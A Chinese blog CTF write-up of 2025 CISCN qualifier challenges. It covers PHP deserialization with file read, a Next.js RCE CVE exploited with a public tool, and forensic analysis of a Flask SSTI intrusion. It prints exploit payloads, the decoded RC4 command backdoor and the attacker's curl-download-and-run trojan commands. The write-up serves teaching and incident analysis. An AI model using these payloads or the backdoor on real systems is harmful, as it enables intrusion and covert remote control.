

恭喜本站入列2026年十年之约行列🎉🎉🎉，感谢大家一直以来的支持！

2812 字

14 分钟

【难】【2025-CCB-CISCN-初赛】部分题目 WriteUp

第十九届全国大学生信息安全竞赛（创新实践能力赛）暨第三届“长城杯”网数智安全大赛（防护赛）初赛题目部分writeup 是我能做出来的几个题的writeup 我是彩笔

2026-01-06

/

 [CTF](/archive/tag/CTF/)

/

 [Web](/archive/tag/Web/)

/

 [CISCN](/archive/tag/CISCN/)

/ ...

阅读量 -

![image](/_astro/2025-CCB-CISCN-Quals-9.Di8fpxrT.png)

# 【难】【2025-CCB-CISCN-初赛】部分题目 WriteUp[#](#难2025-ccb-ciscn-初赛部分题目-writeup)

## 前言[#](#前言)

**题目归档链接**：<https://pan.chuzoux.top/OneDrive%20E3/CTF/CTF-Archives/2025-CCB-CISCN-Quals>

特别感谢 **CTF-Archives** 团队对题目的收集归档

[CTF-Archives

/

2025-CCB-CISCN-Quals

Waiting for api.github.com...

00K

0K

0K

Waiting...](https://github.com/CTF-Archives/2025-CCB-CISCN-Quals)

标题格式为 `题目名称 | 本题解出数`

## Web安全[#](#web安全)

### hellogate | 1187[#](#hellogate--1187)

#### 第一步：使用burp suite直接访问[#](#第一步使用burp-suite直接访问)

我们查看到数据包内的最后含有php代码片段
（其实将图片下载下来 然后用010 editor打开也能看到）

```
1<?php2error_reporting(0);3class A {4    public $handle;5    public function triggerMethod() {6        echo "" . $this->handle;7    }8}9class B {10    public $worker;11    public $cmd;12    public function __toString() {13        return $this->worker->result;14    }15}16class C {17    public $cmd;18    public function __get($name) {19        echo file_get_contents($this->cmd);20    }21}22$raw = isset($_POST['data']) ? $_POST['data'] : '';23header('Content-Type: image/jpeg');24readfile("muzujijiji.jpg");25highlight_file(__FILE__);26$obj = unserialize($_POST['data']);27$obj->triggerMethod();
```

#### 第二步：分析代码漏洞[#](#第二步分析代码漏洞)

一个简单的php反序列化漏洞+文件包含漏洞

我们最后的目的是file\_get\_contents

于是反推链子 C::\_\_get（C::file\_get\_contents） -> B::\_\_toString -> A::triggerMethod

编写 payload

```
1<?php2
3error_reporting(0);4
5class A {6    public $handle;7    public function triggerMethod() {8        echo "" . $this->handle;9    }10}11
12class B {13    public $worker;14    public $cmd;15    public function __toString() {16        return $this->worker->result;17    }18}19class C {20    public $cmd;21    public function __get($name) {22        echo file_get_contents($this->cmd);23    }24}25
26// $raw = isset($_POST['data']) ? $_POST['data'] : '';27// header('Content-Type: image/jpeg');28// readfile("muzujijiji.jpg");29// highlight_file(__FILE__);30
31$a = new A;32$a ->handle=new B;33$a ->handle->worker=new C;34$a ->handle->worker->cmd = "{文件包含}";35echo urlencode(serialize($a));36
37//$obj = $a;38//$obj->triggerMethod();
```

我们就可以调用file\_get\_contents();函数了

同时利用文件包含漏洞进行测试
cmd=“php://filter/read=convert.base64-encode/resource=index.php”

在得到的数据包末尾发现base64数据

```
1PD9waHAKZXJyb3JfcmVwb3J0aW5nKDApOwpjbGFzcyBBIHsKICAgIHB1YmxpYyAkaGFuZGxlOwogICAgcHVibGljIGZ1bmN0aW9uIHRyaWdnZXJNZXRob2QoKSB7CiAgICAgICAgZWNobyAiIiAuICR0aGlzLT5oYW5kbGU7IAogICAgfQp9CmNsYXNzIEIgewogICAgcHVibGljICR3b3JrZXI7CiAgICBwdWJsaWMgJGNtZDsKICAgIHB1YmxpYyBmdW5jdGlvbiBfX3RvU3RyaW5nKCkgewogICAgICAgIHJldHVybiAkdGhpcy0+d29ya2VyLT5yZXN1bHQ7CiAgICB9Cn0KY2xhc3MgQyB7CiAgICBwdWJsaWMgJGNtZDsKICAgIHB1YmxpYyBmdW5jdGlvbiBfX2dldCgkbmFtZSkgewogICAgICAgIGVjaG8gZmlsZV9nZXRfY29udGVudHMoJHRoaXMtPmNtZCk7CiAgICB9Cn0KJHJhdyA9IGlzc2V0KCRfUE9TVFsnZGF0YSddKSA/ICRfUE9TVFsnZGF0YSddIDogJyc7CmhlYWRlcignQ29udGVudC1UeXBlOiBpbWFnZS9qcGVnJyk7CnJlYWRmaWxlKCJtdXp1amlqaWppLmpwZyIpOwpoaWdobGlnaHRfZmlsZShfX0ZJTEVfXyk7CiRvYmogPSB1bnNlcmlhbGl6ZSgkX1BPU1RbJ2RhdGEnXSk7CiRvYmotPnRyaWdnZXJNZXRob2QoKTs=
```

解码

```
1<?php2error_reporting(0);3class A {4    public $handle;5    public function triggerMethod() {6        echo "" . $this->handle;7    }8}9class B {10    public $worker;11    public $cmd;12    public function __toString() {13        return $this->worker->result;14    }15}16class C {17    public $cmd;18    public function __get($name) {19        echo file_get_contents($this->cmd);20    }21}22$raw = isset($_POST['data']) ? $_POST['data'] : '';23header('Content-Type: image/jpeg');24readfile("muzujijiji.jpg");25highlight_file(__FILE__);26$obj = unserialize($_POST['data']);27$obj->triggerMethod();
```

可得存在此漏洞

#### 第三步：猜测读取flag文件[#](#第三步猜测读取flag文件)

通过反序列化和文件包含漏洞
我们尝试读取flag

对flag.php尝试 ——>无数据返回
对/flag尝试 ——>无数据返回

尝试路径穿越

对../flag尝试 ——> 无数据返回
对../../flag尝试 ——> 无数据返回
对../../../flag尝试 ——>返回base64数据 数据如下

```
1ZmxhZ3szMWI5ZjQ4MS0yMmMzLTQzMjYtYjM3NS1jMGRiYmY2Nzc5N2N9
```

解码得到flag

```
1flag{31b9f481-22c3-4326-b375-c0dbbf67797c}
```

### redjs | 720[#](#redjs--720)

> 小明在服务器上部署了一个常用的框架，请你帮忙看看是否有问题。

#### 第一步：分析得到框架版本找到CVE[#](#第一步分析得到框架版本找到cve)

打开网站发现大大的nextjs 发现网站存在 CVE-2025-55182 漏洞

#### 第二部：利用工具进行rce获取flag[#](#第二部利用工具进行rce获取flag)

[sangleshubham

/

React-Security-CVE-2025-55182-Exploit

Waiting for api.github.com...

00K

0K

0K

Waiting...](https://github.com/sangleshubham/React-Security-CVE-2025-55182-Exploit)

Terminal window

```
1node .\react2shell.js url "cat /flag"
```

![image](/_astro/23429f108fe58f5d28c86406f6f66212.DRrYlmJa.png)

直接得到flag

```
1flag{6e53a51c-286d-47e9-924f-c605be8ad31b}
```

## 流量分析[#](#流量分析)

### SnakeBackdoor-1 | 1435[#](#snakebackdoor-1--1435)

> 近期发现公司网络出口出现了异常的通信，现需要通过分析出口流量包，对失陷服务器进行定位。现在需要你从网络攻击数据包中找出漏洞攻击的会话，分析会话编写exp或数据包重放，查找服务器上安装的后门木马，然后分析木马外联地址和通信密钥以及木马启动项位置。 攻击者爆破成功的后台密码是什么？，结果提交形式：flag{xxxxxxxxx}

#### 第一步：找到相关流量包[#](#第一步找到相关流量包)

![image](/_astro/2025-CCB-CISCN-Quals.ClmERjLg.png)

找到http协议中 含有password字段的流量包
我们不难发现 攻击者使用字典暴力破解密码 只需要找到登录成功的流量包即可

#### 第二部：找到登录成功特征[#](#第二部找到登录成功特征)

![image](/_astro/2025-CCB-CISCN-Quals-1.Ujjyr5Bb.png)

如图中的对/admin目录的访问可知此时已经登录成功并进行操作
于是我们在此寻找登录成功的发包即可

#### 第三步：找到登录成功的发包[#](#第三步找到登录成功的发包)

![image](/_astro/2025-CCB-CISCN-Quals-2.C9dAVmKR.png)

我们可以得知 此处登录成功后 黑客被重定向到/admin/panel 下
分解post请求数据包即可获得密码

![image](/_astro/2025-CCB-CISCN-Quals-3.TMT7te-x.png)

Form item: “password” = “zxcvbnm123”

```
1flag{zxcvbnm123}
```

### SnakeBackdoor-2 | 1314[#](#snakebackdoor-2--1314)

> 攻击者通过漏洞利用获取Flask应用的 `SECRET_KEY` 是什么，结果提交形式：flag{xxxxxxxxxx}

#### 第一步：定位到相关数据包[#](#第一步定位到相关数据包)

直接对http协议数据包进行检索 搜索SECRET\_KEY字段
找到唯一数据包No.28825

#### 第二步：分解数据包[#](#第二步分解数据包)

![image](/_astro/2025-CCB-CISCN-Quals-4.BkAbF3j2.png)

```
1<div style="padding:1rem;border:1px solid #ddd">&lt;Config {&#39;DEBUG&#39;: True, &#39;TESTING&#39;: False, &#39;PROPAGATE_EXCEPTIONS&#39;: None, &#39;SECRET_KEY&#39;: &#39;c6242af0-6891-4510-8432-e1cdf051f160&#39;, &#39;SECRET_KEY_FALLBACKS&#39;: None, &#39;PERMANENT_SESSION_LIFETIME&#39;: datetime.timedelta(days=31), &#39;USE_X_SENDFILE&#39;: False, &#39;TRUSTED_HOSTS&#39;: None, &#39;SERVER_NAME&#39;: None, &#39;APPLICATION_ROOT&#39;: &#39;/&#39;, &#39;SESSION_COOKIE_NAME&#39;: &#39;session&#39;, &#39;SESSION_COOKIE_DOMAIN&#39;: None, &#39;SESSION_COOKIE_PATH&#39;: None, &#39;SESSION_COOKIE_HTTPONLY&#39;: True, &#39;SESSION_COOKIE_SECURE&#39;: False, &#39;SESSION_COOKIE_PARTITIONED&#39;: False, &#39;SESSION_COOKIE_SAMESITE&#39;: None, &#39;SESSION_REFRESH_EACH_REQUEST&#39;: True, &#39;MAX_CONTENT_LENGTH&#39;: None, &#39;MAX_FORM_MEMORY_SIZE&#39;: 500000, &#39;MAX_FORM_PARTS&#39;: 1000, &#39;SEND_FILE_MAX_AGE_DEFAULT&#39;: None, &#39;TRAP_BAD_REQUEST_ERRORS&#39;: None, &#39;TRAP_HTTP_EXCEPTIONS&#39;: False, &#39;EXPLAIN_TEMPLATE_LOADING&#39;: False, &#39;PREFERRED_URL_SCHEME&#39;: &#39;http&#39;, &#39;TEMPLATES_AUTO_RELOAD&#39;: None, &#39;MAX_COOKIE_SIZE&#39;: 4093, &#39;PROVIDE_AUTOMATIC_OPTIONS&#39;: True}&gt;</div>
```

得到SECRET\_KEY：c6242af0-6891-4510-8432-e1cdf051f160

flag{c6242af0-6891-4510-8432-e1cdf051f160}

### SnakeBackdoor-3 | 953[#](#snakebackdoor-3--953)

> 攻击者植入的木马使用了加密算法来隐藏通讯内容。请分析注入Payload，给出该加密算法使用的**密钥字符串(Key)** ，结果提交形式：flag{xxxxxxxx}

#### 第一步：找到传输木马文件的数据包[#](#第一步找到传输木马文件的数据包)

![image](/_astro/2025-CCB-CISCN-Quals-5.BeOG3noR.png)

通过这个数据包我们可以发现 这个网站的框架为Python Flask/Jinja2 模板
黑客在尝试 **Python Flask/Jinja2 模板注入 (SSTI)** 攻击

于是我们需要 寻找类似于exec类似的函数来执行相应内容
![image](/_astro/2025-CCB-CISCN-Quals-6.C_xEhYXj.png)
经过检索 我们大概确定了木马植入的数据包 接下来就要对数据包内容进行解析

#### 第二步：检查数据包木马内容[#](#第二步检查数据包木马内容)

提取payload

```
1preview_content={{url_for.__globals__['__builtins__']['exec']("import base64; exec(base64.b64decode('XyA9IGxhbWJkYSBfXy..........'))", {'request':url_for.__globals__['request'],'app':get_flashed_messages.__globals__['current_app']})}}
```

将base64.b64decode()中的内容进行base64解码

```
1_ = lambda __ : __import__('zlib').decompress(__import__('base64').b64decode(__[::-1]));2exec((_)(b'=c4CU3xP+//vPzftv8gri635a0...........'))
```

我们可以看到这边如何处理那一大堆乱码

```
1_ = lambda __ : __import__('zlib').decompress(__import__('base64').b64decode(__[::-1]));2exec((_)
```

其中`[::-1]`表示对字符串反转 然后对反转后的字符串进行`base64.decode`base64解码 然后 Zlib 解压

于是我们对一下乱七八糟一片进行解码

![image](/_astro/2025-CCB-CISCN-Quals-7.5mYMhn9u.png)

然后我们得到新的一大堆字符串

```
1=Mh9tF+P77///Ifl............
```

由于等号前置 于是 我们再次猜测解码方式和上方一样
再次进行多次解码即可得到攻击代码

```
1global exc_class2global code3import os,binascii4exc_class, code = app._get_exc_class_and_code(404)5RC4_SECRET = b'v1p3r_5tr1k3_k3y'6def rc4_crypt(data: bytes, key: bytes) -> bytes:7  S = list(range(256))8  j = 09  for i in range(256):10    j = (j + S[i] + key[i % len(key)]) % 25611    S[i], S[j] = S[j], S[i]12  i = j = 013  res = bytearray()14  for char in data:15    i = (i + 1) % 25616    j = (j + S[i]) % 25617    S[i], S[j] = S[j], S[i]18    res.append(char ^ S[(S[i] + S[j]) % 256])19  return bytes(res)20def backdoor_handler():21  if request.headers.get('X-Token-Auth') != '3011aa21232beb7504432bfa90d32779':22    return "Error"23  enc_hex_cmd = request.form.get('data')24  if not enc_hex_cmd:25    return ""26  try:27    enc_cmd = binascii.unhexlify(enc_hex_cmd)28    cmd = rc4_crypt(enc_cmd, RC4_SECRET).decode('utf-8', errors='ignore')29    output_bytes = getattr(os, 'popen')(cmd).read().encode('utf-8', errors='ignore')30    enc_output = rc4_crypt(output_bytes, RC4_SECRET)31    return binascii.hexlify(enc_output).decode()32  except:33    return "Error"34app.error_handler_spec[None][code][exc_class]=lambda error: backdoor_handler()
```

```
11. 编写解码脚本思路：2
32. 字符串反转 ([::-1])：把字符串倒过来。4
53. Base64 解码 (b64decode)：将倒序后的字符串进行 Base64 解码。6
74. Zlib 解压 (decompress)：将解码后的二进制数据进行解压，得到原始代码。
```

> 这里提供一个大佬写的脚本
>
>
>
> ```
> 1import base642import zlib3import re4import os5import binascii6
> 7# Embedded Payload (extracted from original challenge)8PAYLOAD = b'=c4CU3xP+//vPzftv8gri63......'9
> 10def decrypt_layer(data):11    """12    解密单层逻辑:13    1. 清理空白字符14    2. 字符串逆序 (Reverse)15    3. Base64 解码16    4. Zlib 解压缩17    """18    # 清理可能存在的换行和空格19    data = data.replace(b'\n', b'').replace(b'\r', b'').replace(b' ', b'')20
> 21    # 逆序22    reversed_data = data[::-1]23
> 24    # Base64 解码25    try:26        b64_decoded = base64.b64decode(reversed_data)27    except Exception as e:28        raise ValueError(f"Base64 decode failed: {e}")29
> 30    # Zlib 解压31    try:32        decompressed = zlib.decompress(b64_decoded)33    except Exception as e:34        # 尝试跳过头部或使用 raw deflate35        try:36            decompressed = zlib.decompress(b64_decoded, -15)37        except:38            raise ValueError(f"Zlib decompress failed: {e}")39
> 40    return decompressed41
> 42def analyze_final_code(code_str):43    """分析最终解密出的代码，提取 Key 和 Token"""44    print("\n" + "="*50)45    print("【最终代码分析 / Final Code Analysis】")46    print("="*50)47
> 48    print(code_str)49    print("="*50 + "\n")50
> 51    # 简单的特征提取52    lines = code_str.split('\n')53    for line in lines:54        line = line.strip()55        if "RC4_SECRET" in line or "key" in line.lower():56            print(f"[+] Found Key info: {line}")57        if "X-Token-Auth" in line:58            print(f"[+] Found Auth Token: {line}")59
> 60def main():61    print(f"[*] 开始解密内嵌 Payload")62    print(f"[+] 初始 Payload 长度: {len(PAYLOAD)}")63
> 64    current_payload = PAYLOAD65    layer_count = 066
> 67    while True:68        layer_count += 169        print(f"[*] 正在解密第 {layer_count} 层...", end='\r')70
> 71        try:72            # 解密当前层73            decrypted_bytes = decrypt_layer(current_payload)74            decrypted_code = decrypted_bytes.decode('utf-8')75
> 76            # 检查是否有下一层嵌套77            # 模式: exec((_)(b'...'))78            match = re.search(r"exec\(\(_\)\(b'(.+?)'\)\)", decrypted_code)79
> 80            if match:81                # 提取下一层的 payload，继续循环82                current_payload = match.group(1).encode('utf-8')83            else:84                # 没有匹配到 exec((_)(b'...'))，说明到达最后一层85                print(f"\n[+] 解密完成！共解开 {layer_count} 层嵌套。")86                analyze_final_code(decrypted_code)87                break88
> 89        except Exception as e:90            print(f"\n[-] 在第 {layer_count} 层解密失败: {e}")91            break92
> 93if __name__ == "__main__":94    main()
> ```
>
> 大佬的WP：<https://blog.csdn.net/qq_64028228/article/details/156423776>

#### 第三步：审计代码 找到密钥字符串(Key)[#](#第三步审计代码-找到密钥字符串key)

在攻击代码中 我们找到

```
1RC4_SECRET = b'v1p3r_5tr1k3_k3y'
```

根据下方对rc4\_crypt函数的调用
发现**密钥字符串(Key)** 就是v1p3r\_5tr1k3\_k3y

`flag{v1p3r_5tr1k3_k3y}`

### SnakeBackdoor-4 | 847[#](#snakebackdoor-4--847)

> 攻击者上传了一个二进制后门，请写出**木马进程执行的本体文件**的名称，结果提交形式：flag{xxxxx}，仅写文件名不加路径

#### 第一步：根据**SnakeBackdoor-3**中分析的后门代码[#](#第一步根据snakebackdoor-3中分析的后门代码)

```
1global exc_class2global code3import os,binascii4exc_class, code = app._get_exc_class_and_code(404)5RC4_SECRET = b'v1p3r_5tr1k3_k3y'6def rc4_crypt(data: bytes, key: bytes) -> bytes:7  S = list(range(256))8  j = 09  for i in range(256):10    j = (j + S[i] + key[i % len(key)]) % 25611    S[i], S[j] = S[j], S[i]12  i = j = 013  res = bytearray()14  for char in data:15    i = (i + 1) % 25616    j = (j + S[i]) % 25617    S[i], S[j] = S[j], S[i]18    res.append(char ^ S[(S[i] + S[j]) % 256])19  return bytes(res)20def backdoor_handler():21  if request.headers.get('X-Token-Auth') != '3011aa21232beb7504432bfa90d32779':22    return "Error"23  enc_hex_cmd = request.form.get('data')24  if not enc_hex_cmd:25    return ""26  try:27    enc_cmd = binascii.unhexlify(enc_hex_cmd)28    cmd = rc4_crypt(enc_cmd, RC4_SECRET).decode('utf-8', errors='ignore')29    output_bytes = getattr(os, 'popen')(cmd).read().encode('utf-8', errors='ignore')30    enc_output = rc4_crypt(output_bytes, RC4_SECRET)31    return binascii.hexlify(enc_output).decode()32  except:33    return "Error"34app.error_handler_spec[None][code][exc_class]=lambda error: backdoor_handler()
```

#### 第二步：找到相关攻击数据包[#](#第二步找到相关攻击数据包)

我们发现当http协议头中`X-Token-Auth=3011aa21232beb7504432bfa90d32779`时 才能使用后门
于是我们筛选包含`X-Token-Auth=3011aa21232beb7504432bfa90d32779`的数据包

![image](/_astro/2025-CCB-CISCN-Quals-8.BrI1aFAv.png)

我们发现了多个相关的数据包 其data内容分别是

Terminal window

```
1Form item: "data" = "a6bc"2Form item: "data" = "a3ab330fb285"3Form item: "data" = "acad614ef3d82c8445d275713899f04d0d3819fc3726cf57634b189e0e95cc1f93e57656105246251f453a8396a43a6534"4Form item: "data" = "bab6694ba3c938e64b8d257b7cccee460f6347f4363ed21c300c099f129b99028eb57408024e1c32061a"5Form item: "data" = "a2ae330da7846599188b26257a88f10b50790cb47e6a97177e1053c351"6Form item: "data" = "acb07e4db7c93ece4bcc37246687ae0649614caa3430ce4b"7Form item: "data" = "e0ac7e52fc996cc2038c2d7a3899ed"
```

#### 第三步：对数据包中data进行解密[#](#第三步对数据包中data进行解密)

根据攻击脚本 我们编写data解码程序

```
1import binascii2import sys3
4RC4_SECRET = b'v1p3r_5tr1k3_k3y'5
6def rc4_crypt(data: bytes, key: bytes) -> bytes:7    S = list(range(256))8    j = 09    for i in range(256):10        j = (j + S[i] + key[i % len(key)]) % 25611        S[i], S[j] = S[j], S[i]12    i = j = 013    res = bytearray()14    for char in data:15        i = (i + 1) % 25616        j = (j + S[i]) % 25617        S[i], S[j] = S[j], S[i]18        res.append(char ^ S[(S[i] + S[j]) % 256])19    return bytes(res)20
21def safe_decryptor():22    while True:23        print("\n请输入要解密的字符串:")24        hex_input = input("> ").strip()25        if not hex_input:26            continue27        cipher_bytes = binascii.unhexlify(hex_input)28        decrypted_bytes = rc4_crypt(cipher_bytes, RC4_SECRET)29        plaintext = decrypted_bytes.decode('utf-8')30        print("-" * 20 + " 解密结果" + "-" * 20)31        print(f"\033[1;32m{plaintext}\033[0m")32        print("-" * 60)33
34if __name__ == "__main__":35    safe_decryptor()
```

将data数据依次解码得到所有的命令

Terminal window

```
1id2ls -al3curl 192.168.1.201:8080/shell.zip -o /tmp/123.zip4unzip -P nf2jd092jd01 -d /tmp /tmp/123.zip5mv /tmp/shell /tmp/python3.136chmod +x /tmp/python3.137/tmp/python3.13
```

#### 第四步：分析执行代码内容 找到木马文件[#](#第四步分析执行代码内容-找到木马文件)

依次的作用为

1. `id`查看所在用户权限
2. `ls -al` 确认目录环境
3. `curl 192.168.1.201:8080/shell.zip -o /tmp/123.zip`下载木马文件 输出到`/tmp/123.zip`
4. `unzip -P nf2jd092jd01 -d /tmp /tmp/123.zip`使用密码`nf2jd092jd01`将`123.zip`解压出来
5. `mv /tmp/shell /tmp/python3.13` 将`shell`文件重命名为`python3.13`伪装成python文件 藏在/tmp目录下
6. `chmod +x /tmp/python3.13` 给予`python3.13`文件权限
7. `/tmp/python3.13` 运行伪装成`python3.13`的木马文件

得出**木马进程执行的本体文件**

`flag{python3.13}`

---

## 结语[#](#结语)

剩下的我就不会了 /(ㄒoㄒ)/~~ （赛后没看WP，在准备期末考试）
有时间看懂了WP再进行更新

这次比赛只做出了两道Web和两道流量分析

国赛孤军奋战这一块
​个人排名1400/8000
​队伍排名1200/3000

其中Redjs那个题 是因为最近博客服务器中存在CVE漏洞导致服务器被黑才了解那个CVE

​服务器因cve失陷 比赛因cve拿分



这篇文章是否对你有帮助？

[联系](/posts/pin/)  [赞助](/donate/)

发现错误或想要改进这篇文章？

 [在 GitHub 上编辑此页](https://github.com/chuzouX/fuwari/blob/main/src/content/posts/2025-ccb-ciscn-quals.md)

【难】【2025-CCB-CISCN-初赛】部分题目 WriteUp



作者

chuzouX

发布于

2026-01-06

许可协议

[CC BY-NC-SA 4.0](https://creativecommons.org/licenses/by-nc-sa/4.0/)



[【CVE-2021-44228】log4j2漏洞的验证与利用](/posts/cve-2021-44228/) [【易】【LitCTF-2023】Web题目 WriteUp 合集](/posts/litctf-2023/)

© 2022 - 2026 chuzouX，采用
[CC BY-NC-SA 4.0](https://creativecommons.org/licenses/by-nc-sa/4.0/) 许可。

 [RSS](/rss.xml) /
[网站地图](/sitemap-index.xml)

由
[Astro](https://astro.build) 和
[Fuwari](https://github.com/saicaca/fuwari) 强力驱动

本网站代码
[已开源](https://github.com/chuzouX/fuwari) [(3e52da1 @ 2026-11-25 01:22:20)](https://github.com/chuzouX/fuwari/commit/3e52da1)
 [![image](/favicon/foot-icp.png)鲁ICP备2025189837号-1](https://beian.miit.gov.cn/#/Integrated/index)
 [![image](/favicon/foot-ga.png)鲁公网安备37083102000123号](https://beian.mps.gov.cn/#/query/webSearch?code=37083102000123)

